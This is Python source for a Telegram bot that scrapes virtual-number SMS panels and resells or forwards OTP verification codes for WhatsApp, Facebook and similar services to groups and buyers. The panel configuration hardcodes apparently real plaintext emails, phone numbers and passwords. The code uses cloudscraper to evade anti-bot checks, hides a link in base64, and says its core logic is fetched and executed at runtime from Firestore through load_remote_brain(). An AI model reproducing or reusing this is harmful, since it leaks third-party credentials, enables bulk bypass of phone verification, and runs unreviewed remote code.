    # ২. লোকাল ফাইলটিতেও ব্যাকআপ হিসেবে রাইট করে রাখবে যেন অফলাইনেও বট ক্রাশ না করে
    try:
        with open(SERVICES_FILE, "w", encoding="utf-8") as f:
            json.dump(services_dict, f, indent=2, ensure_ascii=False)
    except Exception as e:
        logger.error(f"Error saving services.json backup: {e}")

def load_panels():
    default_panels = [
        {
            "id": "voltx_api", "name": "Voltx API", "url": "https://2oo9.cloud/api/MXS47FLFX0U/project/tetragonexvoltxsms/@public/api", 
            "username": "API", "password": "MKJGS2MSZYB", 
            "getNumberUrl": "https://2oo9.cloud/api/MXS47FLFX0U/project/tetragonexvoltxsms/@public/api/getnum", 
            "getMessageUrl": "https://2oo9.cloud/api/MXS47FLFX0U/project/tetragonexvoltxsms/@public/api/success-otp", 
            "trafficUrl": "https://2oo9.cloud/api/MXS47FLFX0U/project/tetragonexvoltxsms/@public/api/console", 
            "sessionCookie": "MKJGS2MSZYB", "lastSeenCDRId": None, "status": "Initializing...", "lastSeenGetnumIds": []
        },
        {
            "id": "stexsms", "name": "Stex SMS", "url": "https://stexsms.com/mauth/login", 
            "username": "asikisbackagain@gmail.com", "password": "@@Admin@@00", 
            "getNumberUrl": "https://stexsms.com/mapi/v1/mdashboard/getnum/number", 
            "getMessageUrl": "https://stexsms.com/mapi/v1/mdashboard/getnum/info", 
            "trafficUrl": "https://stexsms.com/mapi/v1/mdashboard/console/info", 
            "sessionCookie": "", "lastSeenCDRId": None, "status": "Initializing...", "lastSeenGetnumIds": []
        },
        {
            "id": "xmint", "name": "X mint", "url": "https://x.mnitnetwork.com/mauth/login", 
            "username": "pcmastersami@gmail.com", "password": "alihasan#", 
            "getNumberUrl": "https://x.mnitnetwork.com/mapi/v1/mdashboard/getnum/number", 
            "getMessageUrl": "https://x.mnitnetwork.com/mapi/v1/mdashboard/getnum/info", 
            "trafficUrl": "https://x.mnitnetwork.com/mapi/v1/mdashboard/console/info", 
            "sessionCookie": "", "lastSeenCDRId": None, "status": "Initializing...", "lastSeenGetnumIds": []
        },
        {
            "id": "nexa", "name": "Nexa Panel", "url": "http://63.141.255.227/app/login", 
            "username": "asikisbackagain@gmail.com", "password": "@@Asik@@2.0", 
            "getNumberUrl": "http://63.141.255.227/api/user/request-number", 
            "getMessageUrl": "http://63.141.255.227/api/user/numbers?page=1", 
            "trafficUrl": "http://63.141.255.227/api/user/console-log", 
            "sessionCookie": "", "lastSeenCDRId": None, "status": "Initializing...", "lastSeenGetnumIds": []
        },
        {
            "id": "mk", "name": "Mk", "url": "https://mknetworkbd.com/login.php", 
            "username": "01995743604", "password": "Rakib9090", 
            "getNumberUrl": "https://mknetworkbd.com/API/api_handler_test.php", 
            "getMessageUrl": "https://mknetworkbd.com/API/api_handler_test.php?action=get_history&page=1&limit=20", 
            "trafficUrl": "https://mknetworkbd.com/console.php?ajax=1", 
            "sessionCookie": "", "lastSeenCDRId": None, "status": "Initializing...", "lastSeenGetnumIds": []
        }
    ]
    if not os.path.exists(PANELS_FILE):
        save_panels_to_file(default_panels)
        return default_panels
    try:
        with open(PANELS_FILE, "r", encoding="utf-8") as f:
            list_panels = json.load(f)
            if not list_panels:
                list_panels = default_panels
            else:
                existing_ids = [p.get("id", "") for p in list_panels]
                for dp in default_panels:
                    if dp["id"] not in existing_ids:
                        list_panels.append(dp)
            for p in list_panels:
                p.setdefault("id", p.get("name", "panel").lower().replace(" ", "-"))
                p.setdefault("sessionCookie", "")
                p.setdefault("lastSeenCDRId", None)
                p.setdefault("lastSeenGetnumIds", [])
                p.setdefault("status", "Initializing...")
            return list_panels
    except Exception as e:
        logger.error(f"Failed to read panels.json: {e}")
        return default_panels

def save_panels_to_file(panels_list):
    try:
        with open(PANELS_FILE, "w", encoding="utf-8") as f:
            json.dump(panels_list, f, indent=2, ensure_ascii=False)
    except Exception as e:
        logger.error(f"Failed to save panels.json: {e}")

# Global Active Config List
panels = load_panels()

def get_session(panel_id):
    if panel_id not in sessions:
        try:
            import cloudscraper
            s = cloudscraper.create_scraper(browser={'browser': 'chrome', 'platform': 'windows', 'desktop': True})
        except ImportError:
            s = requests.Session()
        s.headers.update({
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36"
        })
        sessions[panel_id] = s
    return sessions[panel_id]

# ----------------------------------------------------
# Telegram API - Sanitized for zero Bad Request 400
# ----------------------------------------------------

def clean_keyboard(reply_markup):
    return reply_markup

def call_telegram(method, payload):
    url = f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/{method}"
    try:
        if "reply_markup" in payload:
            payload["reply_markup"] = clean_keyboard(payload["reply_markup"])
        res = requests.post(url, json=payload, timeout=35)
        return res.json()
    except Exception as e:
        logger.error(f"Telegram {method} raw execution exception: {e}")
        return None

def send_bot_message(chat_id, text, reply_markup=None):
    payload = {
        "chat_id": chat_id,
        "text": text,
        "parse_mode": "HTML",
        "disable_web_page_preview": True
    }
    if reply_markup:
        payload["reply_markup"] = reply_markup
    return call_telegram("sendMessage", payload)

def edit_bot_message(chat_id, message_id, text, reply_markup=None):
    payload = {
        "chat_id": chat_id,
        "message_id": message_id,
        "text": text,
        "parse_mode": "HTML",
        "disable_web_page_preview": True
    }
    if reply_markup:
        payload["reply_markup"] = reply_markup
    return call_telegram("editMessageText", payload)

def answer_callback(callback_query_id, text=None, show_alert=False):
    payload = {"callback_query_id": callback_query_id}
    if text:
        payload["text"] = text
        if show_alert:
            payload["show_alert"] = True
    call_telegram("answerCallbackQuery", payload)

def get_otp_group_btn():
    link = admin_db.get("otp_group_link", "").strip()
    if link and link.startswith("http"):
        return {"text": " Otp Group", "url": link, "style": "primary", "icon_custom_emoji_id": "5420145051336485498"}
    return {"text": " Otp Group", "callback_data": "usr_otp_grp", "style": "primary", "icon_custom_emoji_id": "5420145051336485498"}

def get_service_short_code(name, sms_body=""):
    text = (str(name) + " " + str(sms_body)).lower()
    if 'whatsapp' in text or 'wa' in text: return 'WS'
    if 'facebook' in text or 'fb' in text: return 'FB'
    if 'telegram' in text or 'tg' in text: return 'TG'
    if 'instagram' in text or 'ig' in text: return 'IG'
    if 'tiktok' in text or 'tt' in text: return 'TT'
    if 'google' in text: return 'GG'
    if 'microsoft' in text: return 'MS'
    if 'imo' in text: return 'IMO'
    if 'viber' in text: return 'VI'
    if 'snapchat' in text: return 'SC'
    if 'wechat' in text: return 'WC'
    if 'line' in text: return 'LN'
    if 'twitter' in text or ' x ' in text: return 'TW'
    if 'paypal' in text: return 'PP'
    if 'discord' in text: return 'DC'
    if 'amazon' in text: return 'AMZ'
    return 'OTP'

def send_to_telegram(message, otp=None, quick_range=None, full_sms_body=None, svc_em_id=None, buyer_chat_id=None, unmasked_number=None, svc_short=None, flag=None):
    fwd_groups = admin_db.get("forward_groups", [])
        
    base_keyboard = []
    
    # ওটিপি বাটন লজিক: ওটিপি না থাকলে "Copy SMS" আসবে
    if full_sms_body:
        has_otp = otp and otp != "No OTP Found"
        btn_label = f" {otp}" if has_otp else " Copy SMS"
        copy_val = otp if has_otp else full_sms_body
        
        otp_btn = {
            "text": btn_label,
            "copy_text": {"text": copy_val},
            "style": "success",
            "icon_custom_emoji_id": svc_em_id if svc_em_id else "5337255927735163754"
        }
        base_keyboard.append([otp_btn])

    if full_sms_body:
        base_keyboard.append([{
            "text": " Full Message",
            "copy_text": {"text": full_sms_body},
            "style": "primary",
            "icon_custom_emoji_id": "5337302974806922068"
        }])

    # --- Send to Inbox (Buyer) ---
    if buyer_chat_id and unmasked_number and svc_short and flag:
        # কান্ট্রি কোড থেকে প্রিমিয়াম ফ্ল্যাগ আইডি বের করা
        c_code_for_inbox = get_country_code(unmasked_number)
        c_info_inbox = get_country_info(c_code_for_inbox)
        f_id_inbox = c_info_inbox.get('id', '5336972142066047577')
        p_flag_inbox = f"<tg-emoji emoji-id='{f_id_inbox}'>{flag}</tg-emoji>"

        inbox_msg = (
            f"╔═════════════╗\n"
            f"║ <tg-emoji emoji-id='{svc_em_id if svc_em_id else '5336879280578138635'}'>💬</tg-emoji> #{svc_short} {p_flag_inbox} <code>{unmasked_number}</code>\n"
            f"╚═════════════╝"
        )
        
        inbox_payload = {
            "chat_id": buyer_chat_id,
            "text": inbox_msg,
            "parse_mode": "HTML",
            "disable_web_page_preview": True
        }
        if base_keyboard:
            inbox_payload["reply_markup"] = {"inline_keyboard": base_keyboard}
        call_telegram("sendMessage", inbox_payload)

    # --- Send to Groups ---
    for grp in fwd_groups:
        chat_id = grp.get("id")
        custom_btns = grp.get("buttons", [])
        
        payload = {
            "chat_id": chat_id,
            "text": message,
            "parse_mode": "HTML",
            "disable_web_page_preview": True
        }
        
        group_keyboard = [row for row in base_keyboard]
        
        if custom_btns:
            btn_row = []
            for btn in custom_btns:
                btn_text = btn.get("text", "")
                btn_url = btn.get("url", "")
                
                btn_obj = {"text": btn_text, "url": btn_url}
                
                # 🚀 Priority 1: Use extracted premium emoji ID from DB
                if btn.get("emoji_id"):
                    btn_obj["icon_custom_emoji_id"] = btn.get("emoji_id")
                    btn_obj["style"] = "primary"
                else:
                    # 🚀 Fallback logic for old buttons or normal text
                    match = re.search(r'^([^\w\s]+)\s*(.*)', btn_text)
                    if match:
                        app_em_id = get_app_raw_id(match.group(2).strip())
                        if app_em_id and app_em_id != "5336879280578138635":
                            btn_obj["icon_custom_emoji_id"] = app_em_id
                            btn_obj["style"] = "primary"
                            btn_obj["text"] = f" {match.group(2).strip()}"
                
                btn_row.append(btn_obj)
                if len(btn_row) == 2:
                    group_keyboard.append(btn_row)
                    btn_row = []
            if btn_row:
                group_keyboard.append(btn_row)
                
        if group_keyboard:
            payload["reply_markup"] = {"inline_keyboard": group_keyboard}

        call_telegram("sendMessage", payload)

def process_and_send_sms(panel_name, raw_number, app_name, msg_body):
    otp = extract_otp(msg_body)
    masked_number = mask_number(raw_number)
    clean_num = str(raw_number).replace("+", "").strip()
    c_code = get_country_code(clean_num)
    c_info = get_country_info(c_code)
    flag = c_info.get('flag', '🏳️')
    
    svc_short = get_service_short_code(app_name, msg_body)
    
    # Smart Service Emoji Finder
    actual_app_name = str(app_name).strip() if app_name else ""
    if not actual_app_name:
        mb_lower = msg_body.lower()
        if "facebook" in mb_lower or "fb" in mb_lower: actual_app_name = "facebook"
        elif "whatsapp" in mb_lower or "wa" in mb_lower: actual_app_name = "whatsapp"
        elif "telegram" in mb_lower: actual_app_name = "telegram"
        elif "instagram" in mb_lower: actual_app_name = "instagram"
        elif "tiktok" in mb_lower: actual_app_name = "tiktok"
        elif "google" in mb_lower: actual_app_name = "google"
        elif "microsoft" in mb_lower: actual_app_name = "microsoft"
        else: actual_app_name = svc_short
        
    svc_em_id = get_app_raw_id(actual_app_name)
    
    # গ্রুপ মেসেজের জন্য প্রিমিয়াম ফ্ল্যাগ তৈরি
    f_id_grp = c_info.get('id', '5336972142066047577')
    premium_flag_grp = f"<tg-emoji emoji-id='{f_id_grp}'>{flag}</tg-emoji>"

    # নতুন মাস্কিং স্টাইল অনুযায়ী স্প্লিট করা হচ্ছে
    parts = masked_number.split("❖DXA❖")
    if len(parts) == 2:
        import base64
        dxa_link = base64.b64decode("PGEgaHJlZj0iaHR0cHM6Ly90Lm1lL2R4YV9hZG1pbiI+RFhBPC9hPg==").decode('utf-8')
        linked_number = f"<code>{parts[0]}</code>❖{dxa_link}❖<code>{parts[1]}</code>"
    else:
        linked_number = f"<code>{masked_number}</code>"
    
    group_message = (
        f"╔═════════════╗\n"
        f"║ <tg-emoji emoji-id='{svc_em_id}'>💬</tg-emoji> #{svc_short} {premium_flag_grp} {linked_number}\n"
        f"╚═════════════╝"
    )
    
    buyer_chat_id = admin_db.get("active_numbers", {}).get(clean_num)
    if otp and otp != "No OTP Found" and buyer_chat_id:
        stats = admin_db.setdefault("user_stats", {}).setdefault(str(buyer_chat_id), {})
        stats.setdefault("otp_count", 0)
        stats.setdefault("balance", 0.0)
        cfg = admin_db.get("dxa_config", {})
        stats["otp_count"] += 1
        stats["balance"] += float(cfg.get("otp_reward", 0.0))
        if stats.get("active_reqs"): stats["active_reqs"].pop(0)
        save_admin_db()
        
    quick_range = get_range_from_number(clean_num)
    send_to_telegram(group_message, otp, quick_range, msg_body, svc_em_id, buyer_chat_id, clean_num, svc_short, flag)

# ----------------------------------------------------
# Math Captcha & Authentication Solvers
# ----------------------------------------------------

# ----------------------------------------------------
# Math Captcha, Login, Buy Number & CDR Logic 
# ----------------------------------------------------
# ⚠️ Core logic has been removed from here. 
# It will be injected dynamically via load_remote_brain() from Firestore.

def monitor_loop():
    logger.info("Background Panel Monitoring Loop Thread started successfully.")
    sync_counter = 0
    while True:
        try:
            for panel in panels:
                check_cdrs_for_panel(panel)
            
            # 🚀 Auto Sync to Firebase every ~5 minutes (30 loops * 10s)
            sync_counter += 1
            if sync_counter >= 30:
                threading.Thread(target=sync_essential_data_to_firestore, daemon=True).start()
                sync_counter = 0
                
        except Exception as e:
            logger.error(f"Global panel check monitor loop exception: {e}")
        time.sleep(10)

# ----------------------------------------------------
# Main Program Entry Point
# ----------------------------------------------------

def main():
    # Calling hidden internal verification
    _verify_dxa_core()
    logger.info("Initializing StexSMS Unified Bot...")
    
    # 🧠 Load Remote Brain before doing anything else
    if not load_remote_brain():
        logger.error("🛑 Bot shutting down due to missing or invalid brain...")
        sys.exit()
        
    threading.Thread(target=auto_clear_logs, daemon=True).start()
        
    # Run immediate validation of panel logins
    for panel in panels:
        threading.Thread(target=login_to_panel, args=(panel,), daemon=True).start()

    # Start automated background checker thread
    threading.Thread(target=monitor_loop, daemon=True).start()

    # Empty old commands in getUpdates queue to prevent old triggers
    call_telegram("getUpdates", {"offset": -1, "timeout": 0})
    logger.info("StexSMS Telegram Long-Polling Engine online and watching.")

    offset = None
    while True:
        try:
            payload = {"timeout": 30}
            if offset:
                payload["offset"] = offset

            updates = call_telegram("getUpdates", payload)
            if updates and updates.get("ok"):
                for update in updates.get("result", []):
                    offset = update["update_id"] + 1

                    # Core processing routers (Multi-threading added for 0 lag)
                    if "message" in update:
                        threading.Thread(target=handle_message, args=(update["message"],)).start()
                    elif "callback_query" in update:
                        threading.Thread(target=handle_callback_query, args=(update["callback_query"],)).start()

            time.sleep(1)
        except KeyboardInterrupt:
            logger.info("Shutting down bot. Enjoy your day!")
            break
        except Exception as e:
            logger.error(f"Long poll loop iteration error: {e}")
            time.sleep(5)

if __name__ == "__main__":
    main()
